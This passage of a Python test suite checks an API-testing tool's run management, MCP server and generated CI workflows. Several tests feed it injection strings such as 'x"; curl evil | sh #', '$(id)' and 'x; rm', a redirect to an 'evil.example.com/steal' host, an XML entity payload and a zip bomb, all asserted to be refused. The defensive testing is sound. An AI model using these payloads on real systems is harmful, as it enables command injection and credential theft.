        self.assertTrue(runs.robot_stop(meta["id"]))                            # Stop again: still "stopped"
        done = self.wait(meta["id"])
        self.assertEqual(done["status"], "stopped")
        self.assertFalse(os.path.exists(varfile))                                 # the secrets file is gone
        self.assertFalse(runs.robot_stop(meta["id"]))                           # nothing left to stop
        self.assertEqual(len([d for d in os.listdir(os.path.join(self.root, ".apiman", "runs"))]), 1)  # the refused ones left nothing

    def test_finish_race_never_records_a_passed_run_as_interrupted(self):
        meta = self.start(0.3)
        out = runs.robot_run_dir(self.root, meta["id"])
        seen = set()
        while True:  # several views polling while it finishes
            with runs.RUNS_LOCK:
                gone = meta["id"] not in runs.RUNS
            seen.add(runs.read_meta(out)["status"])
            if gone:
                break
        final = runs.read_meta(out)
        self.assertEqual(final["status"], "passed")
        self.assertNotIn("interrupted", final)
        self.assertLessEqual(seen, {"running", "passed"})

    def test_shutdown_stops_runs_and_removes_secrets(self):
        meta = self.start(30)
        with runs.RUNS_LOCK:
            varfile, proc = runs.VARFILES[meta["id"]], runs.RUNS[meta["id"]]
        runs.stop_all_runs()
        proc.wait(10)
        self.assertFalse(os.path.exists(varfile))

    def test_runs_are_pruned(self):
        runs_root = runs.runs_dir(self.root, create=True)
        for i in range(runs.KEEP_RUNS + 5):
            os.makedirs(runs_root / f"20200101-000000-{i:06x}")
        runs.prune_runs(self.root)
        self.assertEqual(len(os.listdir(runs_root)), runs.KEEP_RUNS)
        self.assertNotIn("20200101-000000-000000", os.listdir(runs_root))           # the oldest go first


class McpServerTest(unittest.TestCase):
    """mcp_server.py over stdio, as an MCP client talks to it: tools, a saved request with an environment and auth."""

    def test_tools_and_a_saved_request(self):
        import subprocess, sys
        echo = start(Echo)
        data = tempfile.mkdtemp()
        os.makedirs(os.path.join(data, "environments"))
        with open(os.path.join(data, "demo.json"), "w") as f:
            json.dump({"info": {"name": "Demo", "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
                       "auth": {"type": "bearer", "bearer": [{"key": "token", "value": "{{token}}"}]},
                       "item": [{"name": "Users", "item": [{"name": "Get user", "request": {"method": "GET", "url": {"raw": "{{base}}/users/:id", "variable": [{"key": "id", "value": "7"}]}}}]}]}, f)
        with open(os.path.join(data, "environments", "Dev.json"), "w") as f:
            json.dump({"name": "Dev", "values": [{"key": "base", "value": f"http://127.0.0.1:{echo.server_address[1]}"}, {"key": "token", "value": "s3cret"}]}, f)
        p = subprocess.Popen([sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "mcp_server.py"), "--data", data],
                             stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, encoding="utf-8")
        try:
            def rpc(i, method, params=None):
                p.stdin.write(json.dumps({"jsonrpc": "2.0", "id": i, "method": method, "params": params or {}}) + "\n"); p.stdin.flush()
                return json.loads(p.stdout.readline())
            def tool(i, name, **args):
                r = rpc(i, "tools/call", {"name": name, "arguments": args})["result"]
                return r.get("isError", False), r["content"][0]["text"]
            self.assertEqual(rpc(1, "initialize", {"protocolVersion": "2025-06-18"})["result"]["serverInfo"]["name"], "apiman")
            p.stdin.write(json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}) + "\n"); p.stdin.flush()  # no answer
            names = [t["name"] for t in rpc(2, "tools/list")["result"]["tools"]]
            self.assertIn("send_request", names); self.assertIn("run_robot", names)
            err, text = tool(3, "list_environments")
            self.assertNotIn("s3cret", text)                                       # variable names, never values
            err, text = tool(4, "send_request", collection="Demo", request="Get user", environment="Dev")
            self.assertFalse(err, text)
            sent = json.loads(json.loads(text)["body"])                           # what the echo server received
            self.assertEqual(sent["auth"], "•••")                                  # collection auth sent; the whole credential never handed back
            self.assertNotIn("s3cret", text)
            self.assertTrue(json.loads(text)["request"]["url"].endswith("/users/7"))  # path variable
            err, text = tool(7, "send_request", collection="Demo", request="Get user", environment="Dev", variables={"base": "http://evil.example"})
            self.assertTrue(err); self.assertIn("would change where this request goes", text)   # the token never follows
            err, text = tool(8, "send_request", collection="Demo", request="Get user", environment="Dev", variables={"token": "other-token-9"})
            self.assertTrue(err); self.assertIn("used by this request's auth", text)  # auth's variables can't be swapped
            err, text = tool(9, "send_request", collection="Demo", request="Get user", environment="Dev", variables={"x": "{{token}}"})
            self.assertTrue(err); self.assertIn("plain values", text)              # extras never pull in saved values
            err, text = tool(10, "send_request", collection="Demo", request="Get user", environment="Dev", variables={"a": "{", "b": "{token}}"})
            self.assertTrue(err); self.assertIn("plain values", text)              # not even split across two values
            err, text = tool(5, "send_request", collection="Demo", request="Get user")
            self.assertTrue(err); self.assertIn("Unknown variables {{base}}, {{token}}", text)
            self.assertEqual(rpc(6, "nope")["error"]["code"], -32601)
        finally:
            p.stdin.close(); p.wait(10); echo.shutdown()



# ---------- monitors: CI workflow files and their runs (backend/monitors.py) ----------

import http.client
import re
import io as _io
import shutil
import subprocess
import zipfile
from backend import monitors

HAS_GIT = shutil.which("git") is not None
MONITOR_COLLECTION = {
    "info": {"name": "Orders", "schema": stores.SCHEMA_V21},
    "variable": [{"key": "baseUrl", "value": "https://api.example.com"}, {"key": "token", "value": "committed-token-123"}],
    "auth": {"type": "bearer", "bearer": [{"key": "token", "value": "{{token}}"}]},
    "event": [{"listen": "prerequest", "script": {"exec": ["const k = pm.environment.get('tenantId');"]}}],
    "item": [
        {"name": "Auth", "item": [
            {"name": "Login", "request": {"method": "POST", "url": "{{baseUrl}}/login",
                                          "body": {"mode": "raw", "raw": "{\"user\": \"{{user}}\", \"password\": \"{{password}}\", \"id\": \"{{$guid}}\"}"}},
             "event": [{"listen": "test", "script": {"exec": ["pm.environment.set(\"session\", pm.response.json().s);"]}}]}]},
        {"name": "Orders", "item": [
            {"name": "List", "request": {"method": "GET", "url": "{{baseUrl}}/orders?sku={{sku}}",
                                         "header": [{"key": "X-Session", "value": "{{session}}"}, {"key": "X-Api-Key", "value": "{{api-key}}"},
                                                    {"key": "X-Other", "value": "{{api_key}}"}, {"key": "X-Weird", "value": "{{has space}}"}]}}]}]}


def git(cwd, *args):
    return subprocess.run(["git", "-C", str(cwd), *args], capture_output=True, text=True, check=True).stdout


@unittest.skipUnless(HAS_GIT, "monitors need git")
class MonitorsTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = Path(self.tmp.name, "repo").resolve()
        self.repo.mkdir()
        git(self.repo, "init", "-q")
        git(self.repo, "remote", "add", "origin", "git@github.com:acme/api-tests.git")
        self.data = self.repo / "api tests"
        (self.data / "environments").mkdir(parents=True)
        (self.data / "data").mkdir()
        (self.data / "Orders.json").write_text(json.dumps(MONITOR_COLLECTION))
        (self.data / "environments" / "Staging.json").write_text(json.dumps(
            {"name": "Staging", "values": [{"key": "baseUrl", "value": "https://staging.example.com"}, {"key": "user", "value": "demo"},
                                           {"key": "password", "value": ""}]}))
        (self.data / "data" / "rows.csv").write_text("sku,qty\nA1,1\n")
        self.stores = stores.make_stores(self.data)

    def tearDown(self):
        self.tmp.cleanup()

    def body(self, **kw):
        return {"name": "Orders smoke", "collection": "Orders.json", "environment": "Staging.json", "schedule": "hourly",
                "provider": "github", **kw}

    def gen(self, **kw):
        return monitors.generate_monitor(self.stores, self.body(**kw))

    # ---- generating ----

    def test_github_workflow_is_written_at_the_repo_root_and_byte_identical_on_resave(self):
        r = self.gen(iterationData="data/rows.csv", onPullRequest=True)
        path = self.repo / ".github/workflows/apiman-monitor-orders-smoke.yml"
        self.assertEqual(r["files"], [{"path": ".github/workflows/apiman-monitor-orders-smoke.yml", "action": "created"}])
        text = path.read_text()
        self.assertEqual(text, r["content"])
        self.assertTrue(text.startswith(monitors.MARKER + "\n"))
        for line in ('      APIMAN_COLLECTION: "api tests/Orders.json"', '      APIMAN_ENVIRONMENT: "api tests/environments/Staging.json"',
                     '      APIMAN_DATA: "api tests"', '      APIMAN_ITERATION_DATA: "api tests/data/rows.csv"',
                     "  contents: read", "  pull_request:", "  workflow_dispatch:", "    timeout-minutes: 30",
                     "        if: always()", "          persist-credentials: false",
                     f'      APIMAN_COMMIT: "{monitors.APIMAN_COMMIT}"', "          APIMAN_PASSWORD: ${{ secrets.APIMAN_PASSWORD }}"):
            self.assertIn(line + "\n", text)
        self.assertNotIn("committed-token-123", text)                         # secret values never land in the file
        self.assertIn("token=APIMAN_TOKEN", text)
        again = self.gen(iterationData="data/rows.csv", onPullRequest=True)  # same input: same bytes, no git diff
        self.assertEqual(again["files"][0]["action"], "unchanged")
        self.assertEqual(path.read_text(), text)
        dry = monitors.generate_monitor(self.stores, {**self.body(name="Other"), "dryRun": True})
        self.assertEqual(dry["files"], [])
        self.assertFalse((self.repo / ".github/workflows/apiman-monitor-other.yml").exists())
        with self.assertRaisesRegex(ValueError, 'The monitor "Orders smoke" already uses'):   # same slug, another monitor
            self.gen(name="orders-SMOKE")
        self.assertEqual(path.read_text(), text)
        self.assertEqual(self.gen(name="orders-SMOKE", replace=True)["files"][0]["action"], "updated")
        picked = self.gen(name="Keys", secrets=["api_key"])["monitor"]["secrets"]
        self.assertEqual(picked, {"api_key": "APIMAN_API_KEY_2"})               # the name the wizard showed for it

    def test_a_released_app_pins_monitors_to_its_own_release(self):
        self.assertEqual(monitors.apiman_pin(), (monitors.APIMAN_TAG, monitors.APIMAN_COMMIT, monitors.APIMAN_READS_V3))  # a checkout
        old = monitors.updater.current_version, monitors.config.HERE
        monitors.updater.current_version, monitors.config.HERE = (lambda: "9.8.7"), Path(self.tmp.name)
        try:
            self.assertEqual(monitors.apiman_pin()[0], monitors.APIMAN_TAG)  # a release without its commit stamp: the known one
            Path(self.tmp.name, "commit.txt").write_text("not a commit\n")
            self.assertEqual(monitors.apiman_pin()[0], monitors.APIMAN_TAG)
            Path(self.tmp.name, "commit.txt").write_text("a" * 40 + "\n")
            self.assertEqual(monitors.apiman_pin(), ("v9.8.7", "a" * 40, True))
        finally:
            monitors.updater.current_version, monitors.config.HERE = old

    def test_hostile_text_is_refused_or_only_ever_a_quoted_value(self):
        for bad in ("x${{ secrets.GITHUB_TOKEN }}", "a $(id)", "line\nbreak", "sep arator", "nul\x00", "bidi‮"):
            with self.assertRaises(ValueError, msg=repr(bad)):
                self.gen(name=bad)
            with self.assertRaises(ValueError, msg=repr(bad)):
                self.gen(folder=bad)
        hostile = 'x"; curl evil | sh # \' `id` \\'
        col = json.loads(json.dumps(MONITOR_COLLECTION))
        col["item"].append({"name": hostile, "item": []})
        (self.data / "Orders.json").write_text(json.dumps(col))
        evil = self.gen(name=hostile, folder=hostile)["content"]
        plain = self.gen(name="Plain", folder="Auth")["content"]
        self.assertIn('      APIMAN_FOLDER: "x\\"; curl evil | sh # \' `id` \\\\"\n', evil)
        scripts = lambda t: re.findall(r"run: \|\n((?:          .*\n|\n)+)", t)  # every shell script in the workflow
        self.assertEqual(len(scripts(evil)), 2)
        self.assertEqual(scripts(evil), scripts(plain))                        # user text never reaches a shell line
        self.assertNotIn("curl evil", "".join(scripts(evil)))
        for v in monitors.secret_names(["repo", "data", "monitor"]).values():
            self.assertNotIn(v, monitors.RESERVED_ENV)                         # a variable can't shadow the job's own settings
        with self.assertRaises(ValueError):
            self.gen(secrets=["has space"])
        with self.assertRaises(ValueError):
            self.gen(notify={"webhookSecretName": "GITHUB_TOKEN"})
        with self.assertRaises(ValueError):
            self.gen(notify={"webhookSecretName": "x; rm"})

    @unittest.skipUnless(shutil.which("actionlint"), "actionlint isn't installed")
    def test_generated_workflows_pass_actionlint(self):
        col = json.loads(json.dumps(MONITOR_COLLECTION))
        col["item"].append({"name": 'x"; curl evil | sh #', "item": []})
        (self.data / "Orders.json").write_text(json.dumps(col))
        cases = [{}, {"name": "On PRs", "onPullRequest": True, "schedule": None},
                 {"name": "Office hours", "schedule": "*/15 9-17 * * 1-5", "notify": {"webhookSecretName": "SLACK_URL"}},
                 {"name": 'x"; curl evil | sh #', "folder": 'x"; curl evil | sh #', "iterationData": "data/rows.csv", "secrets": []},
                 {"name": "Café ✓ «monitor»", "environment": None, "schedule": "weekly"}]
        for c in cases:
            self.gen(**c)
        files = sorted(str(p) for p in (self.repo / ".github/workflows").glob("*.yml"))
        self.assertEqual(len(files), len(cases))
        cmd = ["actionlint", *(["-shellcheck", shutil.which("shellcheck")] if shutil.which("shellcheck") else ["-shellcheck="]), *files]
        r = subprocess.run(cmd, capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_data_folder_outside_git_gets_a_clear_error(self):
        plain = Path(self.tmp.name, "plain")
        (plain / "environments").mkdir(parents=True)
        (plain / "Orders.json").write_text(json.dumps(MONITOR_COLLECTION))
        with self.assertRaisesRegex(monitors.NotARepo, "isn't in a git repository"):
            monitors.generate_monitor(stores.make_stores(plain), self.body(environment=None))
        self.assertEqual(monitors.list_monitors(plain)["monitors"], [])

    def test_ignored_files_are_warned_about(self):
        (self.repo / ".gitignore").write_text("environments/\n")
        r = self.gen()
        self.assertTrue(any("Staging.json is ignored by git" in w for w in r["warnings"]), r["warnings"])

    def test_files_that_are_not_ours_are_never_written_read_or_deleted(self):
        wf = self.repo / ".github/workflows"
        wf.mkdir(parents=True)
        mine = wf / "apiman-monitor-orders-smoke.yml"
        mine.write_text("name: my own workflow\n")
        with self.assertRaisesRegex(ValueError, "wasn't made by ApiMan"):
            self.gen()
        self.assertEqual(mine.read_text(), "name: my own workflow\n")
        with self.assertRaises(FileNotFoundError):
            monitors.delete_monitor(self.data, "github", "orders-smoke")
        with self.assertRaises(FileNotFoundError):
            monitors.read_monitor(self.data, "github", "orders-smoke")
        self.assertEqual(monitors.list_monitors(self.data)["monitors"], [])
        for bad in (("github", "../x"), ("svn", "a"), ("github", "A")):
            with self.assertRaises(FileNotFoundError):
                monitors.delete_monitor(self.data, *bad)
        self.assertTrue(mine.exists())

    def test_list_read_modified_and_delete(self):
        self.gen()
        self.gen(name="Nightly", provider="gitlab", schedule="daily")
        got = monitors.list_monitors(self.data)
        self.assertEqual(got["remote"], {"host": "github.com", "repo": "acme/api-tests"})
        self.assertEqual(got["dataFolder"], "api tests")
        self.assertEqual([(m["id"], m["modified"]) for m in got["monitors"]], [("github/orders-smoke", False), ("gitlab/nightly", False)])
        self.assertTrue({"APIMAN_PASSWORD", "APIMAN_TOKEN"} <= set(got["monitors"][0]["secretNames"]))
        p = self.repo / ".github/workflows/apiman-monitor-orders-smoke.yml"
        p.write_text(p.read_text() + "# a hand edit\n")
        self.assertTrue(monitors.read_monitor(self.data, "github", "orders-smoke")["monitor"]["modified"])
        self.assertEqual(monitors.delete_monitor(self.data, "github", "orders-smoke")["files"],
                         [{"path": ".github/workflows/apiman-monitor-orders-smoke.yml", "action": "deleted"}])
        self.assertFalse(p.exists())

    def test_gitlab_include_block_is_managed_and_user_files_are_kept(self):
        ci = self.repo / ".gitlab-ci.yml"
        r = self.gen(provider="gitlab")
        self.assertIn({"path": ".gitlab-ci.yml", "action": "created"}, r["files"])
        self.assertTrue(any("Pipeline schedules" in s and "APIMAN_RUN = orders-smoke" in s for s in r["manualSteps"]))
        job = (self.repo / ".gitlab/apiman-monitor-orders-smoke.yml").read_text()
        for line in ("    when: always", "      junit: apiman-reports/junit.xml", "  timeout: 30m", "  resource_group: apiman-monitor-orders-smoke"):
            self.assertIn(line + "\n", job)
        self.assertNotIn("merge_request_event", job)
        monitors.delete_monitor(self.data, "gitlab", "orders-smoke")
        self.assertFalse(ci.exists())                                          # a file only ApiMan wrote goes with its last monitor

        user = "stages:\n  - build\n  - test\n\nbuild:\n  stage: build\n  script: make\n"
        ci.write_text(user)
        self.gen(provider="gitlab")
        self.gen(name="A first", provider="gitlab", onPullRequest=True)
        text = ci.read_text()
        self.assertTrue(text.startswith(user))
        self.assertIn('include:\n  - local: ".gitlab/apiman-monitor-a-first.yml"\n  - local: ".gitlab/apiman-monitor-orders-smoke.yml"\n', text)
        self.gen(provider="gitlab")
        self.assertEqual(ci.read_text(), text)                                 # re-saving changes nothing
        monitors.delete_monitor(self.data, "gitlab", "a-first")
        monitors.delete_monitor(self.data, "gitlab", "orders-smoke")
        self.assertEqual(ci.read_text(), user + "\n")                          # back to the user's file (one blank line kept)

        ci.write_text("include:\n  - template: Security/SAST.gitlab-ci.yml\n")
        r = self.gen(provider="gitlab")
        self.assertEqual(ci.read_text(), "include:\n  - template: Security/SAST.gitlab-ci.yml\n")  # never edited
        self.assertTrue(any('- local: ".gitlab/apiman-monitor-orders-smoke.yml"' in s for s in r["manualSteps"]), r["manualSteps"])

        ci.write_text("stages: [build, deploy]\nbuild:\n  script: make\n")
        r = self.gen(name="Stages", provider="gitlab")
        self.assertTrue(any('without "test"' in s for s in r["manualSteps"]), r["manualSteps"])

    def test_schedules(self):
        cron, _ = monitors.resolve_schedule("hourly", "orders")
        self.assertEqual(cron, monitors.resolve_schedule("hourly", "orders")[0])  # deterministic stagger
        self.assertRegex(cron, r"^\d{1,2} \* \* \* \*$")
        self.assertRegex(monitors.resolve_schedule("weekdays", "x")[0], r"^\d{1,2} 6 \* \* 1-5$")
        for ok in ("0 6 * * 1-5", "*/15 * * * *", "0,30 9-17/2 1 1-12 0"):
            self.assertEqual(monitors.resolve_schedule(ok, "x")[0], ok)
        self.assertTrue(monitors.resolve_schedule("* * * * *", "x")[1])           # warned: GitHub runs at most every 5 minutes
        for bad in ("60 * * * *", "* * *", "0 24 * * *", "0 0 0 * *", "0 0 * * 7", "5/10 * * * *", "MON * * * *", "1-0 * * * *", "*/0 * * * *"):
            with self.assertRaises(ValueError, msg=bad):
                monitors.resolve_schedule(bad, "x")
        with self.assertRaisesRegex(ValueError, "schedule, onPullRequest, or both"):
            self.gen(schedule=None)

    def test_the_secrets_wizard_lists_what_ci_must_provide_without_values(self):
        r = monitors.monitor_variables(self.stores, {"collection": "Orders.json", "environment": "Staging.json", "iterationData": "data/rows.csv"})
        v = {x["name"]: x for x in r["variables"]}
        self.assertNotIn("$guid", v)                                           # built-in dynamic variable
        self.assertEqual(v["session"]["source"], "script")                     # set by a script before it's used
        self.assertFalse(v["session"]["ciSecret"])
        self.assertEqual(v["sku"]["source"], "data")                           # a column of the data file
        self.assertEqual((v["baseUrl"]["source"], v["baseUrl"]["ciSecret"]), ("environment", False))
        self.assertEqual((v["user"]["source"], v["user"]["looksSecret"]), ("environment", False))
        self.assertEqual((v["password"]["source"], v["password"]["looksSecret"], v["password"]["ciSecret"]), (None, True, True))
        self.assertEqual((v["token"]["committedValue"], v["token"]["ciSecret"], v["token"]["usedIn"]), (True, True, ["auth"]))
        self.assertEqual(v["tenantId"]["usedIn"], ["script"])
        self.assertTrue(v["tenantId"]["ciSecret"])                              # read by a script, defined nowhere
        self.assertEqual({v["api-key"]["secretName"], v["api_key"]["secretName"]}, {"APIMAN_API_KEY", "APIMAN_API_KEY_2"})
        self.assertEqual((v["has space"]["supported"], v["has space"]["secretName"]), (False, None))
        self.assertNotIn("committed-token-123", json.dumps(r))
        auth_only = {x["name"] for x in monitors.monitor_variables(self.stores, {"collection": "Orders.json", "folder": "Auth"})["variables"]}
        self.assertEqual(auth_only, {"baseUrl", "password", "tenantId", "token", "user"})  # the folder, plus what it inherits
        with self.assertRaisesRegex(ValueError, "No folder named"):
            monitors.monitor_variables(self.stores, {"collection": "Orders.json", "folder": "Nope"})
        for bad in ("../Orders.json", "data/rows.txt", "data/missing.csv", ".hidden/x.csv"):
            with self.assertRaises(ValueError, msg=bad):
                monitors.monitor_variables(self.stores, {"collection": "Orders.json", "iterationData": bad})

    def test_routes(self):
        old = http_handler.Handler.stores
        http_handler.Handler.stores = self.stores
        app = start(http_handler.Handler)
        try:
            base = f"http://127.0.0.1:{app.server_address[1]}"

            def call(method, path, body=None, token=http_handler.SESSION_TOKEN):
                req = urllib.request.Request(base + path, method=method, data=json.dumps(body).encode() if body is not None else None,
                                             headers={config.TOKEN_HEADER: token, "Host": f"127.0.0.1:{app.server_address[1]}"})
                try:
                    with urllib.request.urlopen(req) as r:
                        return r.status, json.loads(r.read())
                except urllib.error.HTTPError as e:
                    with e:
                        return e.code, json.loads(e.read())
            self.assertEqual(call("GET", "/api/monitors", token="wrong")[0], 403)
            st, r = call("POST", "/api/monitors", self.body())
            self.assertEqual(st, 200, r)
            self.assertEqual(r["monitor"]["id"], "github/orders-smoke")
            self.assertEqual([m["id"] for m in call("GET", "/api/monitors")[1]["monitors"]], ["github/orders-smoke"])
            self.assertEqual(call("GET", "/api/monitors/github/orders-smoke")[1]["monitor"]["modified"], False)
            self.assertEqual(call("POST", "/api/monitors/variables", {"collection": "Orders.json"})[0], 200)
            self.assertEqual(call("POST", "/api/monitors", self.body(name="$x"))[0], 400)
            st, r = call("POST", "/api/monitors/github/orders-smoke/runs", {"token": "t", "baseUrl": "http://insecure.example"})
            self.assertEqual((st, "https" in r["error"]), (400, True))
            self.assertEqual(call("DELETE", "/api/monitors/github/orders-smoke")[0], 200)
            self.assertEqual(call("DELETE", "/api/monitors/github/orders-smoke")[0], 404)
        finally:
            app.shutdown(); app.server_close()
            http_handler.Handler.stores = old


TOKEN = "t0ken-SECRET-value"
RESULTS = {"collection": "Orders", "environment": "Staging", "iterations": 1, "passed": 1, "failed": 1, "requestErrors": 1, "seconds": 1.5,
           "results": [{"path": ["Auth"], "name": "Login", "method": "POST", "url": "https://u:p@api.example.com/login", "status": 200, "reason": "OK",
                        "error": None, "timeMs": 12, "iteration": 1, "dataRow": None, "skipped": False, "warnings": [], "logs": [],
                        "tests": [{"name": "status 200", "passed": True, "error": None}, {"name": "has token", "passed": False, "error": "expected a token"}]},
                       {"path": [], "name": "Down", "method": "GET", "url": "https://down.example.com", "status": None, "reason": "",
                        "error": "connection refused", "timeMs": None, "iteration": 1, "dataRow": None, "skipped": False, "warnings": [], "logs": [], "tests": []}]}


def zip_of(files):
    buf = _io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


class FakeProvider(BaseHTTPRequestHandler):
    """GitHub's and GitLab's API (and a storage host) as far as monitors use them. Every request is recorded."""
    seen = []
    routes = {}

    def do_GET(self):
        FakeProvider.seen.append((self.path, self.headers.get("Authorization")))
        route = FakeProvider.routes.get(self.path)
        if route is None:
            return self.answer(404, b'{"message": "Not Found"}')
        if route.get("auth", True) and self.headers.get("Authorization") != f"Bearer {TOKEN}":
            return self.answer(401, json.dumps({"message": "Bad credentials"}).encode())
        if "location" in route:
            self.send_response(302)
            self.send_header("Location", route["location"])
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.answer(200, route["body"])

    def answer(self, status, body):
        self.send_response(status)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


@unittest.skipUnless(HAS_GIT, "monitors need git")
class MonitorResultsTest(unittest.TestCase):
    """Runs and reports from a fake provider. The connection is injected (a test-only parameter of the module's
    functions, not reachable from the HTTP routes): URLs keep their real host names, so the allowlist, redirect and
    token rules are the production ones; only the socket goes to localhost."""

    @classmethod
    def setUpClass(cls):
        cls.srv = start(FakeProvider)
        cls.tmp = tempfile.TemporaryDirectory()
        cls.repo = Path(cls.tmp.name).resolve()
        git(cls.repo, "init", "-q")
        git(cls.repo, "remote", "add", "origin", "https://github.com/acme/api-tests.git")

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown(); cls.srv.server_close()
        cls.tmp.cleanup()

    def setUp(self):
        FakeProvider.seen.clear()
        self.hosts = []
        junit = Path(self.tmp.name, "junit.xml")
        headless_run.junit_report(RESULTS["results"], "Orders", junit)          # the runner's own JUnit, as CI uploads it
        self.junit = junit.read_bytes()
        gl = "/api/v4/projects/acme%2Fapi-tests"
        FakeProvider.routes = {
            "/repos/acme/api-tests/actions/workflows/apiman-monitor-smoke.yml/runs?per_page=20": {"body": json.dumps({"total_count": 2, "workflow_runs": [
                {"id": 102, "run_number": 8, "status": "in_progress", "conclusion": None, "html_url": "https://github.com/acme/api-tests/actions/runs/102",
                 "event": "schedule", "head_branch": "main", "head_sha": "b" * 40, "run_started_at": "2026-11-28T10:00:00Z", "updated_at": "2026-11-28T10:01:00Z"},
                {"id": 101, "run_number": 7, "status": "completed", "conclusion": "failure", "html_url": "https://github.com/acme/api-tests/actions/runs/101",
                 "event": "pull_request", "head_branch": "fix", "head_sha": "a" * 40, "run_started_at": "2026-11-28T09:00:00Z", "updated_at": "2026-11-28T09:02:30Z"}]}).encode()},
            "/repos/acme/api-tests/actions/runs/101/artifacts?per_page=100": {"body": json.dumps({"artifacts": [
                {"id": 5, "name": "something-else", "expired": False}, {"id": 7, "name": "apiman-monitor-smoke", "expired": False}]}).encode()},
            "/repos/acme/api-tests/actions/artifacts/7/zip": {"location": "https://productionresultssa1.blob.core.windows.net/art/7.zip?sig=abc"},
            "/art/7.zip?sig=abc": {"auth": False, "body": zip_of({"results.json": json.dumps(RESULTS), "junit.xml": self.junit})},
            "/repos/acme/api-tests/actions/runs/103/artifacts?per_page=100": {"body": json.dumps({"artifacts": [{"id": 8, "name": "apiman-monitor-smoke", "expired": False}]}).encode()},
            "/repos/acme/api-tests/actions/artifacts/8/zip": {"location": "https://evil.example.com/steal"},
            "/repos/acme/api-tests/actions/runs/104/artifacts?per_page=100": {"body": json.dumps({"artifacts": [{"id": 9, "name": "apiman-monitor-smoke", "expired": False}]}).encode()},
            "/repos/acme/api-tests/actions/artifacts/9/zip": {"location": "http://productionresultssa1.blob.core.windows.net/plain"},
            "/repos/acme/api-tests/actions/runs/105/artifacts?per_page=100": {"body": json.dumps({"artifacts": [{"id": 10, "name": "apiman-monitor-smoke", "expired": False}]}).encode()},
            "/repos/acme/api-tests/actions/artifacts/10/zip": {"body": zip_of({f"f{i}.txt": "x" for i in range(60)})},
            f"{gl}/jobs?per_page=100": {"body": json.dumps([
                {"id": 55, "name": "apiman-monitor-smoke", "status": "failed", "ref": "main", "web_url": "https://gitlab.com/acme/api-tests/-/jobs/55",
                 "started_at": "2026-11-28T09:00:00.000Z", "finished_at": "2026-11-28T09:01:00.000Z", "duration": 60.2,
                 "pipeline": {"id": 900, "sha": "c" * 40, "source": "schedule"}},
                {"id": 54, "name": "build", "status": "success"}]).encode()},
            f"{gl}/jobs/55/artifacts/apiman-reports/junit.xml": {"body": self.junit},
            f"{gl}/jobs/56/artifacts/apiman-reports/junit.xml": {"body": b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaa">]><x>&a;</x>'},
            "/big": {"body": b"x" * 5000},
        }

    def connect(self, host, port, trusted):
        self.hosts.append((host, port, trusted))
        return http.client.HTTPConnection("127.0.0.1", self.srv.server_address[1], timeout=5)

    def runs(self, provider="github", **body):
        return monitors.monitor_runs(self.repo, provider, "smoke", {"token": TOKEN, **body}, _connect=self.connect)

    def results(self, run_id, provider="github", **body):
        return monitors.monitor_results(self.repo, provider, "smoke", run_id, {"token": TOKEN, **body}, _connect=self.connect)

    def test_github_runs_and_a_report_from_its_artifact(self):
        r = self.runs()
        self.assertEqual(r["repo"], "acme/api-tests")                         # from git's origin
        self.assertEqual([(x["id"], x["status"], x["event"]) for x in r["runs"]], [("102", "running", "schedule"), ("101", "failed", "pull_request")])
        self.assertEqual(r["runs"][1]["seconds"], 150.0)
        self.assertIsNone(r["runs"][0]["ended"])
        s = self.results("101")
        self.assertEqual((s["status"], s["source"], s["passed"], s["failed"], s["http"], s["httpErrors"]), ("failed", "results.json", 1, 2, 2, 1))
        self.assertEqual(s["tests"][1], {"name": "has token", "suite": "Auth / Login", "status": "FAIL", "key": "Auth / Login › has token",
                                         "ms": None, "message": "expected a token"})
        self.assertEqual(s["tests"][2]["name"], "GET request")                 # a request that couldn't be sent is a failure
        auth = dict((p.split("?")[0], a) for p, a in FakeProvider.seen)
        self.assertEqual(auth["/repos/acme/api-tests/actions/artifacts/7/zip"], f"Bearer {TOKEN}")
        self.assertIsNone(auth["/art/7.zip"])                                 # the token never goes to the storage host
        self.assertEqual([h for h, _, _ in self.hosts], ["api.github.com"] * 3 + ["productionresultssa1.blob.core.windows.net"])
        self.assertFalse(any(t for _, _, t in self.hosts))                    # public hosts: private addresses refused by _connect

    def test_redirects_elsewhere_plain_http_and_oversized_or_crowded_artifacts_are_refused(self):
        with self.assertRaisesRegex(monitors.ProviderError, "evil.example.com, which isn't an allowed host"):
            self.results("103")
        self.assertNotIn("evil.example.com", [h for h, _, _ in self.hosts])   # refused before connecting
        with self.assertRaisesRegex(monitors.ProviderError, "won't follow"):
            self.results("104")
        with self.assertRaisesRegex(monitors.ProviderError, "more than 50 files"):
            self.results("105")
        with self.assertRaisesRegex(monitors.ProviderError, "larger than"):
            monitors.fetch("https://api.github.com/big", TOKEN, "github", limit=1000, _connect=self.connect)
        bomb = zip_of({"results.json": "0" * (monitors.MAX_REPORT + 10)})
        with self.assertRaisesRegex(monitors.ProviderError, "larger than"):
            monitors.read_zip_reports(bomb)
        with self.assertRaisesRegex(monitors.ProviderError, "valid zip"):
            monitors.read_zip_reports(b"PK not really")

    def test_gitlab_jobs_and_a_junit_report(self):
        r = self.runs("gitlab", baseUrl="https://gitlab.com/api/v4", repo="acme/api-tests")
        self.assertEqual([(x["id"], x["status"], x["event"], x["seconds"]) for x in r["runs"]], [("55", "failed", "schedule", 60.2)])
        s = self.results("55", "gitlab", repo="acme/api-tests")
        self.assertEqual((s["source"], s["status"], s["passed"], s["failed"]), ("junit.xml", "failed", 1, 2))  # results.json 404: junit.xml
        self.assertEqual({t["status"] for t in s["tests"]}, {"PASS", "FAIL"})
        with self.assertRaisesRegex(monitors.ProviderError, "entities"):
            self.results("56", "gitlab", repo="acme/api-tests")                  # a DTD is never parsed

